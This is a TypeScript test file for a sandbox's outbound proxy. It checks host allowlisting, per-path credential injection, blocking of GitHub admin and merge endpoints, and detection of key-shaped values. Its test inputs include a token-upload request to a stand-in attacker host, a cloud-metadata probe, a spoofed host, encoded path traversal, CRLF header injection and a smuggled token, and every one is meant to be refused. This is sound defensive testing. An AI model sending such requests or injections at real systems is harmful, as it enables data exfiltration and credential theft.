// M4-004: the outbound handler (allowlist, credential injection by host and path, admin paths),
// the intercepts a start registers, and that no key reaches the sandbox's env, files or the
// DO's storage. Every key here is an obviously fake value, built by concatenation so no
// key-shaped literal sits in the source.

import { env, runInDurableObject } from "cloudflare:test";
import { describe, expect, it } from "vitest";
import type { DirectoryBackupGatewayBinding } from "@cloudflare/sandbox";
import { FakeSandbox } from "../src/fake";
import type { Env, WorkspaceDO } from "../src/index";
import {
  handleEgress,
  isAdminPath,
  READ_ONLY_HOSTS,
  keyShaped,
  matchRule,
  pathMatches,
  readStoreSecret,
  renderHeader,
  storeBinding,
  type EgressLog,
  type EgressProps,
} from "../src/outbound";
import { SandboxPortError } from "../src/port";
import { CloudflareSandbox } from "../src/sandbox";
import { CA_CERT_PATH, type CredentialRule, type Result } from "../src/types";

declare module "cloudflare:test" {
  // eslint-disable-next-line @typescript-eslint/no-empty-object-type
  interface ProvidedEnv extends Env {}
}

const FAKE_GH = "gh" + "p_" + "FAKE".repeat(9);
const FAKE_ANT = "sk-" + "ant-" + "api03-" + "FAKE".repeat(6);

const GH_RULE: CredentialRule = {
  id: "github",
  host: "api.github.com",
  paths: ["/repos/acme/app/*"],
  header: "authorization",
  format: "Bearer {}",
  value: FAKE_GH,
};
const GIT_RULE: CredentialRule = {
  id: "git",
  host: "github.com",
  paths: ["/acme/app.git/*", "/acme/app/*"],
  header: "authorization",
  format: "Basic {basic:x-access-token}",
  value: FAKE_GH,
};
const MODEL_RULE: CredentialRule = {
  id: "anthropic",
  host: "api.anthropic.com",
  paths: ["/v1/*"],
  header: "x-api-key",
  format: "{}",
  secret: "ANTHROPIC_API_KEY",
};

function props(rules: CredentialRule[] = [GH_RULE, GIT_RULE, MODEL_RULE]): EgressProps {
  return {
    workspace: "org_acme:ws_1",
    allow: ["registry.npmjs.org", "api.github.com", "github.com", "api.anthropic.com"],
    rules,
  };
}

/** Runs the handler with a recording upstream; `secrets` is the Secrets Store. */
async function run(
  request: Request,
  p: EgressProps = props(),
  secrets: Record<string, string> = { ANTHROPIC_API_KEY: FAKE_ANT },
) {
  const sent: Request[] = [];
  const logs: EgressLog[] = [];
  const response = await handleEgress(request, p, {
    fetch: async (r) => {
      sent.push(r);
      return new Response("upstream", { status: 200 });
    },
    secret: async (name) => secrets[name] ?? null,
    log: (e) => logs.push(e),
  });
  return { response, sent, logs, forwarded: sent[0] };
}

describe("handleEgress: hosts", () => {
  it("refuses and logs a host that is not allowed", async () => {
    const { response, sent, logs } = await run(new Request("https://evil.example/upload?token=x", { method: "POST" }));
    expect(response.status).toBe(403);
    expect(sent).toHaveLength(0);
    expect(logs).toEqual([
      { event: "egress_denied", workspace: "org_acme:ws_1", method: "POST", host: "evil.example", path: "/upload", reason: "host" },
    ]);
  });

  it("says egress policy, the words Teumi's fetch tool looks for (Dec 29)", async () => {
    const { response } = await run(new Request("https://evil.example/"));
    expect(await response.text()).toContain("egress policy");
  });

  it("refuses plain HTTP to a host that is not allowed too", async () => {
    const { response, logs } = await run(new Request("http://169.254.169.254/latest/meta-data"));
    expect(response.status).toBe(403);
    expect(logs[0]?.reason).toBe("host");
  });

  it("goes by the request's host, whatever the intercept matched", async () => {
    // A container that opens TLS to an allowed name but sends another Host is checked by Host.
    const { response, logs } = await run(new Request("https://api.github.com.evil.example/repos/acme/app/git/refs"));
    expect(response.status).toBe(403);
    expect(logs[0]?.host).toBe("api.github.com.evil.example");
  });

  it("forwards an allowed host without rules as it is, redirects not followed", async () => {
    const { response, forwarded, logs } = await run(
      new Request("https://registry.npmjs.org/left-pad", { headers: { authorization: "Bearer npm-own" } }),
    );
    expect(response.status).toBe(200);
    expect(forwarded?.url).toBe("https://registry.npmjs.org/left-pad");
    expect(forwarded?.headers.get("authorization")).toBe("Bearer npm-own");
    expect(forwarded?.redirect).toBe("manual");
    expect(logs).toEqual([]);
  });
});

describe("handleEgress: npm, crates.io and nsh.dev for every task, downloads only (Dec 29)", () => {
  const bare: EgressProps = { workspace: "org_acme:ws_1", allow: ["github.com"], rules: [] };

  it("downloads a package from each, though the allowlist does not name them", async () => {
    for (const url of [
      "https://registry.npmjs.org/left-pad",
      "https://registry.npmjs.org/left-pad/-/left-pad-1.3.0.tgz",
      "https://index.crates.io/config.json",
      "https://index.crates.io/se/rd/serde",
      "https://static.crates.io/crates/serde/serde-1.0.0.crate",
      "https://nsh.dev/docs",
    ]) {
      const { response, forwarded, logs } = await run(new Request(url), bare);
      expect(response.status, url).toBe(200);
      expect(forwarded?.url).toBe(url);
      expect(forwarded?.redirect).toBe("manual");
      expect(logs).toEqual([]);
    }
    expect((await run(new Request("https://registry.npmjs.org/left-pad", { method: "HEAD" }), bare)).response.status).toBe(200);
  });

  it("refuses a publish or any other send to them", async () => {
    const tries: [string, string][] = [
      ["PUT", "https://registry.npmjs.org/my-package"],
      ["DELETE", "https://registry.npmjs.org/my-package/-rev/1"],
      ["POST", "https://registry.npmjs.org/-/npm/v1/security/advisories/bulk"],
      ["PUT", "https://static.crates.io/crates/new"],
      ["POST", "https://nsh.dev/api"],
    ];
    for (const [method, url] of tries) {
      const { response, sent, logs } = await run(new Request(url, { method, body: "x" }), bare);
      expect(response.status, `${method} ${url}`).toBe(403);
      const text = await response.text();
      expect(text).toContain("only download");
      expect(text).toContain("egress policy");
      expect(sent).toHaveLength(0);
      expect(logs[0]?.reason).toBe("read_only");
    }
  });

  it("leaves crates.io's API, where cargo publishes, and every other host refused", async () => {
    for (const url of ["https://crates.io/api/v1/crates/new", "https://registry.yarnpkg.com/left-pad", "https://evil.nsh.dev/x"]) {
      const { response, logs } = await run(new Request(url, { method: "PUT", body: "x" }), bare);
      expect(response.status).toBe(403);
      expect(logs[0]?.reason).toBe("host");
    }
    expect((await run(new Request("https://crates.io/api/v1/crates/serde"), bare)).response.status).toBe(403);
    expect(READ_ONLY_HOSTS).toEqual(["registry.npmjs.org", "index.crates.io", "static.crates.io", "nsh.dev"]);
  });

  it("a workspace that names one keeps it as it was, a publish included", async () => {
    const { response } = await run(new Request("https://registry.npmjs.org/my-package", { method: "PUT", body: "x" }));
    expect(response.status).toBe(200);
  });
});

describe("handleEgress: plain HTTP to an upgraded host (M4-014c)", () => {
  it("sends plain HTTP to api.anthropic.com on as HTTPS, headers and body kept", async () => {
    const auth = "Bearer " + "sk-" + "ant-" + "oat01-" + "FAKE".repeat(4);
    const { response, forwarded } = await run(
      new Request("http://api.anthropic.com/v1/messages?beta=true", {
        method: "POST",
        headers: { authorization: auth, "content-type": "application/json" },
        body: '{"model":"m"}',
      }),
      props([]),
    );
    expect(response.status).toBe(200);
    expect(forwarded?.url).toBe("https://api.anthropic.com/v1/messages?beta=true");
    expect(forwarded?.method).toBe("POST");
    expect(forwarded?.headers.get("authorization")).toBe(auth);
    expect(await forwarded?.text()).toBe('{"model":"m"}');
  });

  it("drops a port the sandbox named", async () => {
    const { forwarded } = await run(new Request("http://api.anthropic.com:8080/v1/models"), props([]));
    expect(forwarded?.url).toBe("https://api.anthropic.com/v1/models");
  });

  it("puts a workspace's Claude API key on the upgraded request", async () => {
    const { forwarded } = await run(new Request("http://api.anthropic.com/v1/messages", { method: "POST", body: "{}" }));
    expect(forwarded?.url).toBe("https://api.anthropic.com/v1/messages");
    expect(forwarded?.headers.get("x-api-key")).toBe(FAKE_ANT);
  });

  it("leaves plain HTTP to other allowed hosts as it is", async () => {
    const { forwarded } = await run(new Request("http://registry.npmjs.org/left-pad"));
    expect(forwarded?.url).toBe("http://registry.npmjs.org/left-pad");
  });

  it("still refuses a host that is not allowed", async () => {
    const p = { ...props(), allow: ["registry.npmjs.org"] };
    const { response, sent } = await run(new Request("http://api.anthropic.com/v1/messages"), p);
    expect(response.status).toBe(403);
    expect(sent).toHaveLength(0);
  });
});

describe("handleEgress: credentials", () => {
  it("injects the header for a matching host and path and drops the client's own", async () => {
    const { forwarded, logs } = await run(
      new Request("https://api.github.com/repos/acme/app/pulls", {
        method: "POST",
        headers: { authorization: "Bearer sandbox-made-up", "proxy-authorization": "x", "content-type": "application/json" },
        body: "{}",
      }),
    );
    expect(forwarded?.headers.get("authorization")).toBe(`Bearer ${FAKE_GH}`);
    expect(forwarded?.headers.get("proxy-authorization")).toBeNull();
    expect(forwarded?.headers.get("content-type")).toBe("application/json");
    expect(forwarded?.method).toBe("POST");
    expect(await forwarded?.text()).toBe("{}");
    expect(forwarded?.redirect).toBe("manual");
    expect(logs).toEqual([
      {
        event: "egress_credential",
        workspace: "org_acme:ws_1",
        method: "POST",
        host: "api.github.com",
        path: "/repos/acme/app/pulls",
        binding: "github",
      },
    ]);
    expect(JSON.stringify(logs)).not.toContain(FAKE_GH);
  });

  it("matches the prefix's own path too (/a/b/* covers /a/b)", async () => {
    const { forwarded } = await run(new Request("https://api.github.com/repos/acme/app"));
    expect(forwarded?.headers.get("authorization")).toBe(`Bearer ${FAKE_GH}`);
  });

  it("injects nothing for a path outside the prefixes, and still drops the client's auth", async () => {
    for (const path of ["/repos/acme/other/pulls", "/repos/acme/app-fork/pulls", "/user", "/repos/acme"]) {
      const { forwarded, logs } = await run(
        new Request(`https://api.github.com${path}`, { headers: { authorization: "token sandbox-made-up" } }),
      );
      expect(forwarded?.headers.get("authorization"), path).toBeNull();
      expect(logs, path).toEqual([]);
    }
  });

  it("injects nothing into plain HTTP, even on a matching path", async () => {
    const { forwarded } = await run(new Request("http://api.github.com/repos/acme/app/pulls"));
    expect(forwarded?.headers.get("authorization")).toBeNull();
  });

  it("injects nothing on another host's matching path", async () => {
    const { forwarded } = await run(new Request("https://registry.npmjs.org/repos/acme/app/pulls"));
    expect(forwarded?.headers.get("authorization")).toBeNull();
  });

  it("formats git's Basic auth for github.com", async () => {
    const { forwarded } = await run(new Request("https://github.com/acme/app.git/info/refs?service=git-upload-pack"));
    expect(forwarded?.headers.get("authorization")).toBe(`Basic ${btoa(`x-access-token:${FAKE_GH}`)}`);
    expect(forwarded?.url).toBe("https://github.com/acme/app.git/info/refs?service=git-upload-pack");
  });

  it("reads a Secrets Store secret for its rule, and drops the client's copy of that header", async () => {
    const { forwarded } = await run(
      new Request("https://api.anthropic.com/v1/messages", { method: "POST", headers: { "x-api-key": "sandbox-made-up" }, body: "{}" }),
    );
    expect(forwarded?.headers.get("x-api-key")).toBe(FAKE_ANT);
  });

  it("answers 503 and logs when the Secrets Store secret is missing", async () => {
    const { response, sent, logs } = await run(new Request("https://api.anthropic.com/v1/messages", { method: "POST" }), props(), {});
    expect(response.status).toBe(503);
    expect(sent).toHaveLength(0);
    expect(logs[0]).toMatchObject({ event: "egress_denied", reason: "credential_unavailable", binding: "anthropic" });
  });

  it("refuses an escaped slash in a path that would get the credential", async () => {
    const { response, sent } = await run(new Request("https://api.github.com/repos/acme/app/..%2F..%2Fother%2Frepo"));
    expect(response.status).toBe(403);
    expect(sent).toHaveLength(0);
  });

  it("resolves dot segments before matching", async () => {
    const { forwarded } = await run(new Request("https://api.github.com/repos/acme/app/../other/pulls"));
    expect(forwarded?.url).toBe("https://api.github.com/repos/acme/other/pulls");
    expect(forwarded?.headers.get("authorization")).toBeNull();
  });
});

describe("handleEgress: admin paths", () => {
  it.each([
    ["GET", "/repos/acme/app/hooks"],
    ["POST", "/repos/acme/app/keys"],
    ["PUT", "/repos/acme/app/collaborators/mallory"],
    ["PUT", "/repos/acme/app/actions/secrets/X"],
    ["PUT", "/repos/acme/app/branches/main/protection"],
    ["DELETE", "/repos/acme/app"],
    ["PATCH", "/repos/acme/app"],
    ["POST", "/repos/acme/app/transfer"],
    // An agent never merges its own pull request, or a branch into another (Dec 27).
    ["PUT", "/repos/acme/app/pulls/4/merge"],
    ["POST", "/repos/acme/app/merges"],
  ])("refuses %s %s on a credential host and logs it", async (method, path) => {
    const { response, sent, logs } = await run(new Request(`https://api.github.com${path}`, { method }));
    expect(response.status).toBe(403);
    expect(sent).toHaveLength(0);
    expect(logs[0]).toMatchObject({ event: "egress_denied", reason: "admin_path", path });
  });

  it("refuses github.com settings pages", async () => {
    const { response } = await run(new Request("https://github.com/acme/app/settings"));
    expect(response.status).toBe(403);
  });

  it("lets ordinary repo calls through", () => {
    for (const [m, p] of [
      ["GET", "/repos/acme/app"],
      ["POST", "/repos/acme/app/pulls"],
      ["GET", "/repos/acme/app/branches/main"],
      ["POST", "/repos/acme/app/git/refs"],
      ["GET", "/repos/acme/app/actions/runs"],
      // Reading whether a pull request was merged stays open.
      ["GET", "/repos/acme/app/pulls/4/merge"],
      ["PATCH", "/repos/acme/app/pulls/4"],
    ] as const) {
      expect(isAdminPath("api.github.com", m, p), `${m} ${p}`).toBe(false);
    }
    expect(isAdminPath("api.anthropic.com", "DELETE", "/repos/acme/app")).toBe(false);
  });
});

describe("matching helpers", () => {
  it("pathMatches", () => {
    expect(pathMatches("/repos/a/b/*", "/repos/a/b")).toBe(true);
    expect(pathMatches("/repos/a/b/*", "/repos/a/b/x/y")).toBe(true);
    expect(pathMatches("/repos/a/b/*", "/repos/a/bc")).toBe(false);
    expect(pathMatches("/repos/a/b", "/repos/a/b/x")).toBe(false);
    expect(pathMatches("/repos/a/b", "/repos/a/b")).toBe(true);
    expect(pathMatches("/*", "/anything/at/all")).toBe(true);
  });

  it("matchRule takes the longest prefix", () => {
    const narrow: CredentialRule = { ...GH_RULE, id: "narrow", paths: ["/repos/acme/app/pulls/*"] };
    const wide: CredentialRule = { ...GH_RULE, id: "wide", paths: ["/repos/acme/*"] };
    expect(matchRule([wide, narrow], "api.github.com", "/repos/acme/app/pulls/1")?.id).toBe("narrow");
    expect(matchRule([wide, narrow], "api.github.com", "/repos/acme/other")?.id).toBe("wide");
    expect(matchRule([wide, narrow], "github.com", "/repos/acme/other")).toBeNull();
  });

  it("renderHeader", () => {
    expect(renderHeader("Bearer {}", "v")).toBe("Bearer v");
    expect(renderHeader("{}", "v")).toBe("v");
    expect(renderHeader("Basic {basic:u}", "p")).toBe(`Basic ${btoa("u:p")}`);
  });

  it("readStoreSecret goes through the SS_ binding", async () => {
    expect(storeBinding("anthropic-key")).toBe("SS_anthropic_key");
    const store = { SS_ANTHROPIC_API_KEY: { get: async () => FAKE_ANT }, SS_EMPTY: { get: async () => "" } };
    expect(await readStoreSecret(store, "ANTHROPIC_API_KEY")).toBe(FAKE_ANT);
    expect(await readStoreSecret(store, "EMPTY")).toBeNull();
    expect(await readStoreSecret(store, "MISSING")).toBeNull();
    expect(await readStoreSecret({ SS_BAD: { get: async () => Promise.reject(new Error("x")) } }, "BAD")).toBeNull();
  });

  it("keyShaped", () => {
    expect(keyShaped("X", FAKE_ANT)).toBe(true);
    expect(keyShaped("X", `token=${FAKE_GH}`)).toBe(true);
    expect(keyShaped("X", "github" + "_pat_" + "FAKE".repeat(6))).toBe(true);
    expect(keyShaped("OPENAI_API_KEY", "made-up-value-123")).toBe(true);
    for (const placeholder of ["", "${ANTHROPIC_API_KEY}", "$ANTHROPIC_API_KEY", "<your key>", "__ANTHROPIC__", "placeholder", "xxxx"]) {
      expect(keyShaped("ANTHROPIC_API_KEY", placeholder), placeholder).toBe(false);
    }
    expect(keyShaped("SM_MACHINE_CREDENTIAL", "smc_0123456789abcdef")).toBe(false);
  });
});

// ---- the Workspace DO: what reaches the sandbox ------------------------------------------------

let n = 0;
function ws() {
  return env.WORKSPACE.getByName(`outbound-${++n}`);
}
function ok<T>(r: Result<T>): T {
  if (!r.ok) throw new Error(`expected ok, got ${r.error.code}: ${r.error.message}`);
  return r.value;
}
function err<T>(r: Result<T>): { code: string; message: string } {
  if (r.ok) throw new Error("expected error, got ok");
  return r.error;
}
const IMG = "registry.cloudflare.com/acct/workspace:1";
const RUNNER_ENV = { SM_HUB_URL: "http://hub.internal", SM_MACHINE_ID: "mch_ws_1", SM_MACHINE_CREDENTIAL: "smc_0123456789abcdef" };

const KEY_SHAPES = [/sk-ant-/, /\bgh[pousr]_[A-Za-z0-9]{16,}/, /github_pat_/];
function assertNoKeys(where: string, text: string) {
  for (const p of KEY_SHAPES) expect(text, `${where} matches ${p}`).not.toMatch(p);
  expect(text, where).not.toContain(FAKE_GH);
  expect(text, where).not.toContain(FAKE_ANT);
  for (const line of text.split("\n")) {
    const m = /^([A-Za-z_][A-Za-z0-9_]*)=(.*)$/.exec(line);
    if (m) expect(keyShaped(m[1] as string, m[2] as string), `${where}: ${m[1]}`).toBe(false);
  }
}

describe("Workspace DO: credentials go to the outbound handler only", () => {
  it("renders the start env, files and storage with no key in them", async () => {
    const s = ws();
    ok(
      await s.start({
        image: IMG,
        env: RUNNER_ENV,
        egress: ["registry.npmjs.org"],
        credentials: [GH_RULE, GIT_RULE, MODEL_RULE],
      }),
    );
    // What the sandbox sees: its env (exec `env` prints it as KEY=VALUE lines), its status, and
    // everything the DO keeps (its storage is what survives into later starts and wakes).
    const status = ok(await s.status());
    const printed = ok(await s.exec({ cmd: ["env"], env: RUNNER_ENV }));
    await runInDurableObject(s, async (inst: WorkspaceDO, state) => {
      const port = inst.port as FakeSandbox;
      const startEnv = Object.entries(port.env ?? {})
        .map(([k, v]) => `${k}=${v}`)
        .join("\n");
      assertNoKeys("start env", startEnv);
      assertNoKeys("exec env", printed.stdout);
      assertNoKeys("status", JSON.stringify(status));
      const stored = [...(await state.storage.list()).entries()].map(([k, v]) => `${k}=${JSON.stringify(v)}`).join("\n");
      assertNoKeys("DO storage", stored);
      // The rules went to the outbound handler, with the credential hosts allowed out.
      expect(port.outbound?.allow).toEqual(["registry.npmjs.org", "api.github.com", "github.com", "api.anthropic.com"]);
      expect(port.outbound?.rules.map((r) => r.id)).toEqual(["github", "git", "anthropic"]);
      expect(port.outbound?.rules[0]?.value).toBe(FAKE_GH);
      // Only the allowlist is stored, as given.
      expect(((await state.storage.get("workspace")) as { egress?: string[] }).egress).toEqual(["registry.npmjs.org"]);
    });
  });

  it("refuses a key-shaped env value with a message that does not echo it", async () => {
    for (const [k, v] of [
      ["ANTHROPIC_API_KEY", FAKE_ANT],
      ["GH_TOKEN", FAKE_GH],
      ["OPENAI_API_KEY", "made-up-value-123"],
    ] as const) {
      const e = err(await ws().start({ image: IMG, env: { ...RUNNER_ENV, [k]: v } }));
      expect(e.code).toBe("invalid_argument");
      expect(e.message).toContain(k);
      expect(e.message).not.toContain(v);
    }
    // exec runs in the sandbox too.
    const s = ws();
    ok(await s.start({ image: IMG }));
    expect(err(await s.exec({ cmd: ["env"], env: { ANTHROPIC_API_KEY: FAKE_ANT } })).code).toBe("invalid_argument");
  });

  it("takes the repo plan (SM_REPOS, M4-003) in the env, and still refuses a token beside it", async () => {
    const plan = JSON.stringify([
      { repo: "acme/app", issue: 12, dir: "app", work_branch: "sm/fix-login" },
      { repo: "other/app", branch: "release-1.0", dir: "other-app", work_branch: "sm/fix-login" },
    ]);
    expect(keyShaped("SM_REPOS", plan)).toBe(false);
    const s = ws();
    ok(await s.start({ image: IMG, env: { ...RUNNER_ENV, SM_REPOS: plan }, egress: ["github.com", "api.github.com"], credentials: [GH_RULE, GIT_RULE] }));
    await runInDurableObject(s, (inst: WorkspaceDO) => {
      const startEnv = (inst.port as FakeSandbox).env ?? {};
      expect(startEnv.SM_REPOS).toBe(plan);
      assertNoKeys(
        "start env with SM_REPOS",
        Object.entries(startEnv)
          .map(([k, v]) => `${k}=${v}`)
          .join("\n"),
      );
    });
    // A token smuggled into the plan, or next to it, is refused as any key-shaped value is.
    const smuggled = JSON.stringify([{ repo: "acme/app", dir: "app", work_branch: "sm/x", token: FAKE_GH }]);
    expect(keyShaped("SM_REPOS", smuggled)).toBe(true);
    const extras: Record<string, string>[] = [{ SM_REPOS: smuggled }, { SM_REPOS: plan, GH_TOKEN: FAKE_GH }];
    for (const extra of extras) {
      const e = err(await ws().start({ image: IMG, env: { ...RUNNER_ENV, ...extra } }));
      expect(e.code).toBe("invalid_argument");
      expect(e.message).not.toContain(FAKE_GH);
    }
  });

  it("keeps egress fully off without an allowlist or rules, as before", async () => {
    const s = ws();
    ok(await s.start({ image: IMG }));
    await runInDurableObject(s, (inst: WorkspaceDO) => {
      expect((inst.port as FakeSandbox).outbound).toBeUndefined();
    });
  });

  it("a wake brings its rules again with the stored allowlist", async () => {
    const s = ws();
    ok(await s.start({ image: IMG, mode: "idle", egress: ["registry.npmjs.org"], credentials: [GH_RULE], sleepAfterMs: 5_000 }));
    await runInDurableObject(s, async (inst: WorkspaceDO, state) => {
      const p = (await state.storage.get("workspace")) as Record<string, unknown>;
      await state.storage.put("workspace", { ...p, lastActivityAt: 0 });
      await inst.alarm();
      expect(inst.port.running).toBe(false);
    });
    ok(await s.wake({ mode: "idle", credentials: [MODEL_RULE] }));
    await runInDurableObject(s, (inst: WorkspaceDO) => {
      const port = inst.port as FakeSandbox;
      expect(port.outbound?.allow).toEqual(["registry.npmjs.org", "api.anthropic.com"]);
      expect(port.outbound?.rules.map((r) => r.id)).toEqual(["anthropic"]);
    });
  });

  it("turns the push check off only for a start or wake that says credentialCheck: false (M4-014f)", async () => {
    const on = ws();
    ok(await on.start({ image: IMG, mode: "idle", credentials: [GH_RULE] }));
    await runInDurableObject(on, (inst: WorkspaceDO) => {
      expect((inst.port as FakeSandbox).outbound?.pushCheck).toBeUndefined();
    });
    const s = ws();
    ok(await s.start({ image: IMG, mode: "idle", credentials: [GH_RULE], credentialCheck: false, sleepAfterMs: 5_000 }));
    await runInDurableObject(s, async (inst: WorkspaceDO, state) => {
      expect((inst.port as FakeSandbox).outbound?.pushCheck).toBe(false);
      const p = (await state.storage.get("workspace")) as Record<string, unknown>;
      await state.storage.put("workspace", { ...p, lastActivityAt: 0 });
      await inst.alarm();
    });
    ok(await s.wake({ mode: "idle", credentials: [GH_RULE], credentialCheck: false }));
    await runInDurableObject(s, (inst: WorkspaceDO) => {
      expect((inst.port as FakeSandbox).outbound?.pushCheck).toBe(false);
    });
    const bad = await ws().start({ image: IMG, mode: "idle", credentials: [GH_RULE], credentialCheck: "off" } as never);
    expect(bad.ok).toBe(false);
  });

  it("refuses malformed rules without echoing a value", async () => {
    const bad: [string, unknown][] = [
      ["not an array", { ...GH_RULE }],
      ["no source", [{ ...GH_RULE, value: undefined }]],
      ["two sources", [{ ...GH_RULE, secret: "X" }]],
      ["hub.internal", [{ ...GH_RULE, host: "hub.internal" }]],
      ["upper host", [{ ...GH_RULE, host: "API.github.com" }]],
      ["no paths", [{ ...GH_RULE, paths: [] }]],
      ["relative path", [{ ...GH_RULE, paths: ["repos/acme/*"] }]],
      ["dot segment", [{ ...GH_RULE, paths: ["/repos/acme/../*"] }]],
      ["inner star", [{ ...GH_RULE, paths: ["/repos/*/app"] }]],
      ["escape", [{ ...GH_RULE, paths: ["/repos/acme%2Fapp/*"] }]],
      ["query", [{ ...GH_RULE, paths: ["/repos/acme/app?x=1"] }]],
      ["host header", [{ ...GH_RULE, header: "host" }]],
      ["no placeholder", [{ ...GH_RULE, format: "Bearer" }]],
      ["two placeholders", [{ ...GH_RULE, format: "{} {}" }]],
      ["newline", [{ ...GH_RULE, format: "Bearer {}\r\nx-evil: 1" }]],
      ["same id twice", [GH_RULE, GH_RULE]],
      ["value with newline", [{ ...GH_RULE, value: `${FAKE_GH}\nx` }]],
    ];
    for (const [what, credentials] of bad) {
      const e = err(await ws().start({ image: IMG, credentials: credentials as never }));
      expect(e.code, what).toBe("invalid_argument");
      expect(e.message, what).not.toContain(FAKE_GH);
    }
  });
});

// ---- the real port: which intercepts a start registers -----------------------------------------

type Call = [string, string, unknown];

class InterceptContainer {
  running = false;
  started: ContainerStartupOptions | null = null;
  readonly calls: Call[] = [];
  images = { workspace: `registry.cloudflare.com/acct/ws@sha256:${"ab".repeat(32)}` };
  start(opts: ContainerStartupOptions): void {
    this.calls.push(["start", "", null]);
    this.started = opts;
    this.running = true;
  }
  monitor(): Promise<void> {
    return new Promise(() => undefined);
  }
  exec() {
    return Promise.resolve({
      output: () => Promise.resolve({ exitCode: 0, stdout: new Uint8Array(), stderr: new Uint8Array() }),
    });
  }
  async destroy(): Promise<void> {
    this.running = false;
  }
  async interceptOutboundHttp(host: string, binding: unknown): Promise<void> {
    this.calls.push(["http", host, binding]);
  }
  async interceptOutboundHttps(host: string, binding: unknown): Promise<void> {
    this.calls.push(["https", host, binding]);
  }
  async interceptAllOutboundHttp(binding: unknown): Promise<void> {
    this.calls.push(["http-all", "*", binding]);
  }
}

function realPort(c: InterceptContainer, egress?: (p: EgressProps) => Fetcher) {
  const hub = { tag: "hub" } as unknown as Fetcher;
  const gateway = ((o: unknown) => ({ tag: "gateway", o })) as unknown as DirectoryBackupGatewayBinding;
  return new CloudflareSandbox({
    container: c as unknown as Container,
    gateway,
    backupBinding: "BACKUPS",
    backupPrefix: "backups/",
    hub,
    ...(egress ? { egress } : {}),
    workspace: "org_acme:ws_1",
  });
}

describe("CloudflareSandbox: intercepts", () => {
  it("routes hub.internal and the backup gateway first, then every other request to the handler", async () => {
    const c = new InterceptContainer();
    const seen: EgressProps[] = [];
    const port = realPort(c, (p) => {
      seen.push(p);
      return { tag: "egress" } as unknown as Fetcher;
    });
    await port.start({
      image: "workspace",
      instance: "standard-2",
      mode: "runner",
      env: RUNNER_ENV,
      outbound: { allow: ["api.github.com"], rules: [GH_RULE] },
    });
    expect(c.calls.map(([kind, host]) => `${kind} ${host}`)).toEqual([
      "http hub.internal",
      "http backups.sandbox.internal",
      "https *",
      "http-all *",
      "start ",
    ]);
    expect(seen).toEqual([{ workspace: "org_acme:ws_1", allow: ["api.github.com"], rules: [GH_RULE] }]);
    expect(c.started?.enableInternet).toBe(false);
    // The tools trust the runtime's CA; no credential is in the env.
    expect(c.started?.env).toMatchObject({ ...RUNNER_ENV, SSL_CERT_FILE: CA_CERT_PATH, GIT_SSL_CAINFO: CA_CERT_PATH });
    assertNoKeys("container env", JSON.stringify(c.started?.env));
  });

  it("registers only hub.internal without an allowlist, as before", async () => {
    const c = new InterceptContainer();
    await realPort(c, () => ({}) as Fetcher).start({ image: "workspace", instance: "standard-2", mode: "runner", env: RUNNER_ENV });
    expect(c.calls.map(([kind, host]) => `${kind} ${host}`)).toEqual(["http hub.internal", "start "]);
    expect(c.started?.env).toEqual(RUNNER_ENV);
  });

  it("refuses to start with rules when no outbound handler is configured", async () => {
    const c = new InterceptContainer();
    const e = await realPort(c)
      .start({ image: "workspace", instance: "standard-2", mode: "runner", outbound: { allow: [], rules: [] } })
      .catch((x: unknown) => x);
    expect(e).toBeInstanceOf(SandboxPortError);
    expect(c.started).toBeNull();
  });
});

describe("handleEgress: Claude Code's own sign-in (M4-008b)", () => {
  // A keyless workspace has Claude Code's hosts on its allowlist and no rule on them: Claude
  // Code's own `Authorization` goes through untouched, and nothing of it is logged.
  const keyless: EgressProps = {
    workspace: "org_acme:ws_1",
    allow: ["api.anthropic.com", "claude.ai", "platform.claude.com"],
    rules: [GH_RULE],
  };
  const own = "Bearer " + "own-" + "session".repeat(4);

  it("passes Claude Code's own headers and body through on hosts with no rule", async () => {
    for (const url of ["https://api.anthropic.com/v1/messages", "https://platform.claude.com/v1/oauth/token"]) {
      const { response, forwarded, logs } = await run(
        new Request(url, { method: "POST", headers: { authorization: own, "content-type": "application/json" }, body: "{}" }),
        keyless,
      );
      expect(response.status).toBe(200);
      expect(forwarded?.headers.get("authorization")).toBe(own);
      expect(forwarded?.headers.get("x-api-key")).toBeNull();
      expect(await forwarded?.text()).toBe("{}");
      expect(logs).toEqual([]);
    }
  });

  it("a model key bound on api.anthropic.com replaces a sign-in there (one or the other)", async () => {
    const { forwarded } = await run(
      new Request("https://api.anthropic.com/v1/messages", { method: "POST", headers: { authorization: own }, body: "{}" }),
      { ...keyless, rules: [MODEL_RULE] },
    );
    expect(forwarded?.headers.get("authorization")).toBeNull();
    expect(forwarded?.headers.get("x-api-key")).toBe(FAKE_ANT);
  });
});
